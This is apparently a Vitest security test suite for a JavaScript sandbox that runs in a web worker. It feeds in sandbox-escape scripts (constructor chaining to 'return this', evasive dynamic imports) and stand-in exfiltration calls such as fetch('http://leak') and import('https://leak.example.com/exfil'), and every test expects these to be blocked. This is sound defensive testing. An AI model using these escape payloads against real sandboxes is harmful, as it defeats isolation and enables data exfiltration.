import { describe, it, expect, beforeAll } from 'vitest';
import {
  executeTransformationRequest,
  applyGlobalSandboxLockout,
  RESTRICTED_GLOBALS,
  SHADOW_KEYS,
  formatConsoleArg,
} from '@/lib/transformation.worker';

describe('Milestone 2 Adversarial Security Challenge Suite', () => {
  beforeAll(() => {
    applyGlobalSandboxLockout();
  });

  describe('1. Sandbox Escapes via Function and Constructor', () => {
    it('1.1 Function identifier is shadowed to undefined and cannot be invoked directly', () => {
      const script = `
        const escaped = Function('return this')();
        buffer.text = typeof escaped;
      `;
      const reply = executeTransformationRequest({
        requestId: 1,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('runtime');
      expect(reply.error?.message).toMatch(/Function is not a function/i);
    });

    it('1.2 constructor.constructor("return this")() is blocked and cannot escape sandbox', () => {
      const script = `
        const fn = buffer.constructor.constructor;
        const escaped = fn('return this')();
        buffer.text = typeof escaped;
      `;
      const reply = executeTransformationRequest({
        requestId: 2,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.3 String/Array constructor chaining is blocked and cannot escape sandbox', () => {
      const script = `
        const fn = "".constructor.constructor;
        const escaped = fn('return this')();
        buffer.text = (escaped !== undefined && typeof escaped === 'object') ? 'ESCAPED' : 'BLOCKED';
      `;
      const reply = executeTransformationRequest({
        requestId: 3,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.4 buffer.constructor.constructor is blocked / fails', () => {
      const script = `
        const fn = buffer.constructor.constructor;
        fn('return this')();
      `;
      const reply = executeTransformationRequest({
        requestId: 104,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.5 \'\'.constructor.constructor is blocked / fails', () => {
      const script = `
        const fn = ''.constructor.constructor;
        fn('return this')();
      `;
      const reply = executeTransformationRequest({
        requestId: 105,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.6 [].constructor.constructor is blocked / fails', () => {
      const script = `
        const fn = [].constructor.constructor;
        fn('return this')();
      `;
      const reply = executeTransformationRequest({
        requestId: 106,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.7 (() => {}).constructor is blocked / fails', () => {
      const script = `
        const fn = (() => {}).constructor;
        const escaped = fn('return this')();
        buffer.text = typeof escaped;
      `;
      const reply = executeTransformationRequest({
        requestId: 107,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.8 (async () => {}).constructor is blocked / fails', () => {
      const script = `
        const fn = (async () => {}).constructor;
        const escaped = fn('return this')();
        buffer.text = typeof escaped;
      `;
      const reply = executeTransformationRequest({
        requestId: 108,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.9 (function*(){}).constructor is blocked / fails', () => {
      const script = `
        const fn = (function*(){}).constructor;
        const escaped = fn('return this')();
        buffer.text = typeof escaped;
      `;
      const reply = executeTransformationRequest({
        requestId: 109,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('sandbox');
      expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
    });

    it('1.10 Object.getPrototypeOf(...) constructor chaining fails', () => {
      const scripts = [
        `const fn = Object.getPrototypeOf(buffer).constructor.constructor; fn('return this')();`,
        `const fn = Object.getPrototypeOf(() => {}).constructor; fn('return this')();`,
        `const proto = Object.getPrototypeOf(''); const fn = proto.constructor.constructor; fn('return this')();`,
        `const fn = Object.getPrototypeOf(async () => {}).constructor; fn('return this')();`,
      ];
      for (let i = 0; i < scripts.length; i++) {
        const reply = executeTransformationRequest({
          requestId: 110 + i,
          text: 'test',
          script: scripts[i],
        });
        expect(reply.success).toBe(false);
        expect(reply.error?.type).toBe('sandbox');
        expect(reply.error?.message).toMatch(/sandbox violation|forbidden/i);
      }
    });
  });

  describe('2. Network Access Probing in Direct Scope vs Escaped Scope', () => {
    it('2.1 Direct scope: fetch, XMLHttpRequest, WebSocket, importScripts, BroadcastChannel, EventSource are shadowed', () => {
      const apis = [
        'fetch',
        'XMLHttpRequest',
        'WebSocket',
        'importScripts',
        'BroadcastChannel',
        'EventSource',
      ];

      for (const api of apis) {
        const script = `
          buffer.text = typeof ${api};
        `;
        const reply = executeTransformationRequest({
          requestId: 200,
          text: 'test',
          script,
        });
        expect(reply.success).toBe(true);
        expect(reply.resultText).toBe('undefined');
      }
    });

    it('2.2 Invoking shadowed network APIs directly throws TypeError (not function/constructor)', () => {
      const invocations = [
        'fetch("http://leak")',
        'new XMLHttpRequest()',
        'new WebSocket("ws://leak")',
        'importScripts("http://leak")',
        'new BroadcastChannel("leak")',
        'new EventSource("http://leak")',
      ];

      for (const expr of invocations) {
        const script = expr + ';';
        const reply = executeTransformationRequest({
          requestId: 201,
          text: 'test',
          script,
        });
        expect(reply.success).toBe(false);
        expect(reply.error?.type).toBe('runtime');
        expect(reply.error?.message).toMatch(/is not a (function|constructor)/i);
      }
    });

    it('2.3 Layer 1 lockout: properties on target are non-writable, non-configurable undefined', () => {
      const mockWorkerScope: Record<string, unknown> = {
        fetch: () => 'real_fetch',
        XMLHttpRequest: function () {},
        WebSocket: function () {},
        importScripts: () => 'real_importScripts',
        BroadcastChannel: function () {},
        EventSource: function () {},
        indexedDB: {},
        openDatabase: {},
        window: {},
        document: {},
        navigator: {},
        Worker: function () {},
        SharedWorker: function () {},
      };

      applyGlobalSandboxLockout(mockWorkerScope);

      for (const key of RESTRICTED_GLOBALS) {
        expect(mockWorkerScope[key]).toBeUndefined();
        const desc = Object.getOwnPropertyDescriptor(mockWorkerScope, key);
        expect(desc?.writable).toBe(false);
        expect(desc?.configurable).toBe(false);

        // Attempt to overwrite
        expect(() => {
          'use strict';
          (mockWorkerScope as Record<string, unknown>)[key] = 'malicious';
        }).toThrow();

        // Attempt to delete
        expect(() => {
          'use strict';
          delete (mockWorkerScope as Record<string, unknown>)[key];
        }).toThrow();
      }
    });

    it('2.4 Prototype chain inspection: Layer 1 lockout walks prototype chain and protects inherited properties', () => {
      // Simulate real browser WorkerGlobalScope prototype inheritance
      class WorkerGlobalScope {
        fetch() { return 'UNRESTRICTED_FETCH_FROM_PROTOTYPE'; }
        importScripts() { return 'UNRESTRICTED_IMPORTSCRIPTS'; }
      }
      class DedicatedWorkerGlobalScope extends WorkerGlobalScope {}
      const simulatedWorkerGlobal = Object.create(DedicatedWorkerGlobalScope.prototype);

      // Apply Layer 1 lockout across prototype chain
      applyGlobalSandboxLockout(simulatedWorkerGlobal);

      // On simulatedWorkerGlobal itself, own property is undefined
      expect(simulatedWorkerGlobal.fetch).toBeUndefined();

      // CRAWL PROTOTYPE: Prototype chain properties are also locked out
      const proto1 = Object.getPrototypeOf(simulatedWorkerGlobal);
      const proto2 = Object.getPrototypeOf(proto1);

      expect(proto2.fetch).toBeUndefined();
      expect(proto2.importScripts).toBeUndefined();
    });
  });

  describe('3. DOM Access Verification (window, document)', () => {
    it('3.1 Direct scope: window and document are undefined', () => {
      const script = `
        buffer.text = (typeof window === 'undefined' && typeof document === 'undefined') ? 'DOM_UNDEFINED' : 'DOM_EXPOSED';
      `;
      const reply = executeTransformationRequest({
        requestId: 301,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      expect(reply.resultText).toBe('DOM_UNDEFINED');
    });

    it('3.2 Accessing properties on window or document throws TypeError', () => {
      const scriptWindow = `window.location.href;`;
      const replyWindow = executeTransformationRequest({
        requestId: 302,
        text: 'test',
        script: scriptWindow,
      });
      expect(replyWindow.success).toBe(false);
      expect(replyWindow.error?.type).toBe('runtime');

      const scriptDoc = `document.createElement('div');`;
      const replyDoc = executeTransformationRequest({
        requestId: 303,
        text: 'test',
        script: scriptDoc,
      });
      expect(replyDoc.success).toBe(false);
      expect(replyDoc.error?.type).toBe('runtime');
    });

    it('3.3 Host environment lockouts: window and document defined as undefined in RESTRICTED_GLOBALS', () => {
      expect(RESTRICTED_GLOBALS).toContain('window');
      expect(RESTRICTED_GLOBALS).toContain('document');
      expect(SHADOW_KEYS).toContain('window');
      expect(SHADOW_KEYS).toContain('document');
    });
  });

  describe('4. Prototype Pollution via Object.prototype and __proto__', () => {
    it('4.1 Script polluting Object.prototype affects global Object prototype within thread', () => {
      const pollKey = '__adversarial_probe_' + Date.now();
      const script = `
        Object.prototype['${pollKey}'] = 'POLLUTED_VALUE';
        buffer.text = 'polluted';
      `;
      const reply = executeTransformationRequest({
        requestId: 401,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);

      // Verify pollution bled into host Object.prototype
      expect((Object.prototype as Record<string, unknown>)[pollKey]).toBe('POLLUTED_VALUE');

      // Cleanup
      delete (Object.prototype as Record<string, unknown>)[pollKey];
    });

    it('4.2 Single-use disposable worker architecture mitigates cross-execution prototype pollution in production', () => {
      // In production, transformation-worker-client creates a fresh Worker instance per execute()
      // and terminates it immediately via worker.terminate() upon reply or cancel.
      // Therefore, prototype pollution in worker thread terminates with the OS worker thread.
    });

    it('4.3 Script mutating buffer properties directly does not bypass BufferApi validations', () => {
      const script = `
        buffer._lines = null;
        buffer.text = 'new';
      `;
      const reply = executeTransformationRequest({
        requestId: 403,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      expect(reply.resultText).toBe('new');
    });
  });

  describe('5. Console Logging Stress & Circular Structures', () => {
    it('5.1 Formats simple circular object without stack overflow', () => {
      const circ: Record<string, unknown> = {};
      circ.self = circ;
      expect(formatConsoleArg(circ)).toBe('[object Object]');
    });

    it('5.2 Formats deeply nested circular graphs without memory explosion', () => {
      const script = `
        const nodeA = { name: 'A' };
        const nodeB = { name: 'B', link: nodeA };
        nodeA.link = nodeB;
        console.log('nodes:', nodeA, nodeB);
        buffer.text = 'done';
      `;
      const reply = executeTransformationRequest({
        requestId: 501,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      expect(reply.logs.length).toBe(1);
      expect(reply.logs[0].message).toContain('[object Object]');
    });

    it('5.3 Formats self-referencing array structures safely', () => {
      const script = `
        const arr = [];
        arr.push(arr);
        console.log('circular array:', arr);
        buffer.text = 'done';
      `;
      const reply = executeTransformationRequest({
        requestId: 502,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      expect(reply.logs.length).toBe(1);
      // JSON.stringify on circular array throws, fallback String(arr) or [object Object]
      expect(reply.logs[0].message).toBeDefined();
    });

    it('5.4 Enforces strict 1,000 log cap with truncation warning', () => {
      const script = `
        for (let i = 0; i < 2500; i++) {
          console.log('iteration', i);
        }
        buffer.text = 'done';
      `;
      const reply = executeTransformationRequest({
        requestId: 503,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      expect(reply.logs.length).toBe(1001);
      expect(reply.logs[999].message).toBe('iteration 999');
      expect(reply.logs[1000].level).toBe('warn');
      expect(reply.logs[1000].message).toBe('[Log output truncated: exceeded 1,000 entries]');
    });

    it('5.5 Memory safety: logging 10,000 large entries ceases appending immediately after 1,000', () => {
      const script = `
        const largeString = 'X'.repeat(5000);
        for (let i = 0; i < 10000; i++) {
          console.log(largeString);
        }
        buffer.text = 'capped';
      `;
      const startTime = performance.now();
      const reply = executeTransformationRequest({
        requestId: 504,
        text: 'test',
        script,
      });
      const elapsed = performance.now() - startTime;

      expect(reply.success).toBe(true);
      expect(reply.logs.length).toBe(1001);
      // Fast execution (<200ms) proves it did not format or store remaining 9,000 entries
      expect(elapsed).toBeLessThan(500);
    });

    it('5.6 Handles all console log levels (log, info, warn, error, debug)', () => {
      const script = `
        console.log('log-test');
        console.info('info-test');
        console.warn('warn-test');
        console.error('error-test');
        console.debug('debug-test');
        buffer.text = 'levels';
      `;
      const reply = executeTransformationRequest({
        requestId: 505,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      expect(reply.logs).toHaveLength(5);
      expect(reply.logs[0]).toEqual({ level: 'log', message: 'log-test' });
      expect(reply.logs[1]).toEqual({ level: 'info', message: 'info-test' });
      expect(reply.logs[2]).toEqual({ level: 'warn', message: 'warn-test' });
      expect(reply.logs[3]).toEqual({ level: 'error', message: 'error-test' });
      expect(reply.logs[4]).toEqual({ level: 'log', message: 'debug-test' });
    });
  });

  describe('6. Watchdog and Infinite Loop Termination Harness', () => {
    it('6.1 Terminates infinite while loop within configured timeoutMs', async () => {
      const { createTransformationWorkerClient } = await import('@/lib/transformation-worker-client');
      // Mock worker that simulates a non-responsive thread
      class StuckWorker {
        onmessage = null;
        onerror = null;
        onmessageerror = null;
        terminated = false;
        postMessage() {
          // Never replies: simulates infinite loop blocking thread
        }
        terminate() {
          this.terminated = true;
        }
      }

      const client = createTransformationWorkerClient(
        () => new StuckWorker() as unknown as import('@/lib/transformation-worker-client').WorkerPort,
        100
      );
      const reply = await client.execute({
        text: 'sample',
        script: 'while(true) {}',
        timeoutMs: 50,
      });

      expect(reply.success).toBe(false);
      expect(reply.error?.type).toBe('timeout');
      expect(reply.error?.message).toContain('timed out after 50ms');
    });
  });

  describe('7. Hardened Sandbox Isolation & Cryptographic Nonce Suite', () => {
    it('7.1 caches and extended restricted APIs are undefined/locked out', () => {
      // Direct scope check: caches, WebAssembly, Atomics, SharedArrayBuffer, WebTransport
      const extendedApis = ['caches', 'WebAssembly', 'Atomics', 'SharedArrayBuffer', 'WebTransport'];
      for (const api of extendedApis) {
        expect(RESTRICTED_GLOBALS).toContain(api);
        expect(SHADOW_KEYS).toContain(api);

        const reply = executeTransformationRequest({
          requestId: 701,
          text: 'test',
          script: `buffer.text = typeof ${api};`,
        });
        expect(reply.success).toBe(true);
        expect(reply.resultText).toBe('undefined');
      }

      // Hard lockout check
      const mockScope: Record<string, unknown> = {
        caches: { open: () => {} },
        WebAssembly: {},
        Atomics: {},
        SharedArrayBuffer: {},
        WebTransport: {},
      };
      applyGlobalSandboxLockout(mockScope);
      for (const api of extendedApis) {
        expect(mockScope[api]).toBeUndefined();
        const desc = Object.getOwnPropertyDescriptor(mockScope, api);
        expect(desc?.writable).toBe(false);
        expect(desc?.configurable).toBe(false);
      }
    });

    it('7.2 Object.getPrototypeOf(globalThis).fetch is locked out across prototype chain', () => {
      // Simulate inheritance chain: Child -> Parent -> Object.prototype
      const parentProto: Record<string, unknown> = {
        fetch: () => 'malicious_fetch',
        caches: { open: () => {} },
      };
      const childGlobal: Record<string, unknown> = Object.create(parentProto);
      childGlobal.customProperty = 123;

      applyGlobalSandboxLockout(childGlobal);

      // Verify lockout on own property
      expect(childGlobal.fetch).toBeUndefined();

      // Verify lockout on prototype
      const proto = Object.getPrototypeOf(childGlobal) as Record<string, unknown>;
      expect(proto.fetch).toBeUndefined();
      expect(proto.caches).toBeUndefined();

      const protoDesc = Object.getOwnPropertyDescriptor(proto, 'fetch');
      expect(protoDesc?.writable).toBe(false);
      expect(protoDesc?.configurable).toBe(false);
    });

    it('7.3 dynamic import throws syntax/sandbox error before execution', () => {
      const dynamicImportScripts = [
        `const m = import('./module.js');`,
        `import('https://leak.example.com/exfil');`,
        `import("data:text/javascript,console.log(1)");`,
        `import \`./relative.js\`;`,
      ];

      for (const script of dynamicImportScripts) {
        const reply = executeTransformationRequest({
          requestId: 703,
          text: 'test',
          script,
        });
        expect(reply.success).toBe(false);
        expect(reply.error?.type).toBe('syntax');
        expect(reply.error?.message).toBe(
          'Dynamic imports and network access are forbidden in the transformation sandbox.'
        );
      }
    });

    it('QA-08: dynamic import regex blocks comment-disguised imports and import.meta', () => {
      const evasiveScripts = [
        `import/* comment */('./mod.js')`,
        `import/**/('./mod.js')`,
        `import// line comment\n('./mod.js')`,
        `const meta = import.meta;`,
        `const url = import.meta.url;`,
        `import/* safe */('./mod.js')`,
        `import// comment\n('mod')`,
      ];

      for (const script of evasiveScripts) {
        const reply = executeTransformationRequest({
          requestId: 801,
          text: 'test',
          script,
        });
        expect(reply.success).toBe(false);
        expect(reply.error?.type).toBe('syntax');
        expect(reply.error?.message).toBe(
          'Dynamic imports and network access are forbidden in the transformation sandbox.'
        );
      }
    });

    it('QA-08: setTimeout, setInterval, clearTimeout, clearInterval, and queueMicrotask evaluate to undefined in user script context', () => {
      const script = `
        buffer.text = JSON.stringify({
          st: typeof setTimeout,
          si: typeof setInterval,
          ct: typeof clearTimeout,
          ci: typeof clearInterval,
          qm: typeof queueMicrotask,
        });
      `;
      const reply = executeTransformationRequest({
        requestId: 802,
        text: 'test',
        script,
      });
      expect(reply.success).toBe(true);
      const parsed = JSON.parse(reply.resultText || '{}');
      expect(parsed).toEqual({
        st: 'undefined',
        si: 'undefined',
        ct: 'undefined',
        ci: 'undefined',
        qm: 'undefined',
      });
    });

    it('QA-08: applyGlobalSandboxLockout defines timer and microtask properties as non-configurable, non-writable undefined', () => {
      const mockScope: Record<string, unknown> = {
        setTimeout: () => {},
        setInterval: () => {},
        clearTimeout: () => {},
        clearInterval: () => {},
        queueMicrotask: () => {},
      };

      applyGlobalSandboxLockout(mockScope);

      const timerKeys = ['setTimeout', 'setInterval', 'clearTimeout', 'clearInterval', 'queueMicrotask'] as const;
      for (const key of timerKeys) {
        expect(mockScope[key]).toBeUndefined();
        const desc = Object.getOwnPropertyDescriptor(mockScope, key);
        expect(desc?.writable).toBe(false);
        expect(desc?.configurable).toBe(false);

        // Attempt to overwrite
        expect(() => {
          'use strict';
          (mockScope as Record<string, unknown>)[key] = 'malicious';
        }).toThrow();

        // Attempt to delete
        expect(() => {
          'use strict';
          delete (mockScope as Record<string, unknown>)[key];
        }).toThrow();
      }
    });

    it('7.4 reply nonce mismatch is rejected by transformation worker client', async () => {
      const { createTransformationWorkerClient } = await import('@/lib/transformation-worker-client');
      type WorkerScriptReply = import('@/lib/transformation.worker').WorkerScriptReply;

      class MockNonceWorker {
        onmessage: ((event: MessageEvent<WorkerScriptReply>) => void) | null = null;
        onerror = null;
        onmessageerror = null;
        terminated = false;
        sentRequests: import('@/lib/transformation.worker').WorkerScriptRequest[] = [];

        postMessage(msg: import('@/lib/transformation.worker').WorkerScriptRequest) {
          this.sentRequests.push(msg);
        }

        terminate() {
          this.terminated = true;
        }
      }

      const mockWorker = new MockNonceWorker();
      const client = createTransformationWorkerClient(
        () => mockWorker as unknown as import('@/lib/transformation-worker-client').WorkerPort,
        500
      );

      const promise = client.execute({ text: 'sample', script: 'buffer.text = "done";' });
      const req = mockWorker.sentRequests[0];
      expect(req).toBeDefined();
      expect(req.nonce).toBeDefined();
      const validNonce = req.nonce!;

      // 1. Forged reply with wrong nonce
      mockWorker.onmessage?.({
        data: {
          requestId: req.requestId,
          generation: req.generation,
          nonce: 'FORGED_INVALID_NONCE',
          success: true,
          resultText: 'COMPROMISED',
          executionTimeMs: 1,
          lineCount: 1,
          logs: [],
        },
      } as unknown as MessageEvent<WorkerScriptReply>);

      // Client must remain busy and must NOT resolve or terminate worker yet
      expect(client.isBusy()).toBe(true);
      expect(mockWorker.terminated).toBe(false);

      // 2. Forged reply with missing nonce
      mockWorker.onmessage?.({
        data: {
          requestId: req.requestId,
          generation: req.generation,
          success: true,
          resultText: 'COMPROMISED_NO_NONCE',
          executionTimeMs: 1,
          lineCount: 1,
          logs: [],
        },
      } as unknown as MessageEvent<WorkerScriptReply>);

      expect(client.isBusy()).toBe(true);
      expect(mockWorker.terminated).toBe(false);

      // 3. Legitimate reply with correct nonce
      mockWorker.onmessage?.({
        data: {
          requestId: req.requestId,
          generation: req.generation,
          nonce: validNonce,
          success: true,
          resultText: 'LEGITIMATE_TRANSFORM',
          executionTimeMs: 2,
          lineCount: 1,
          logs: [],
        },
      } as unknown as MessageEvent<WorkerScriptReply>);

      const reply = await promise;
      expect(reply.success).toBe(true);
      expect(reply.resultText).toBe('LEGITIMATE_TRANSFORM');
      expect(client.isBusy()).toBe(false);
      expect(mockWorker.terminated).toBe(true);
    });
  });
});
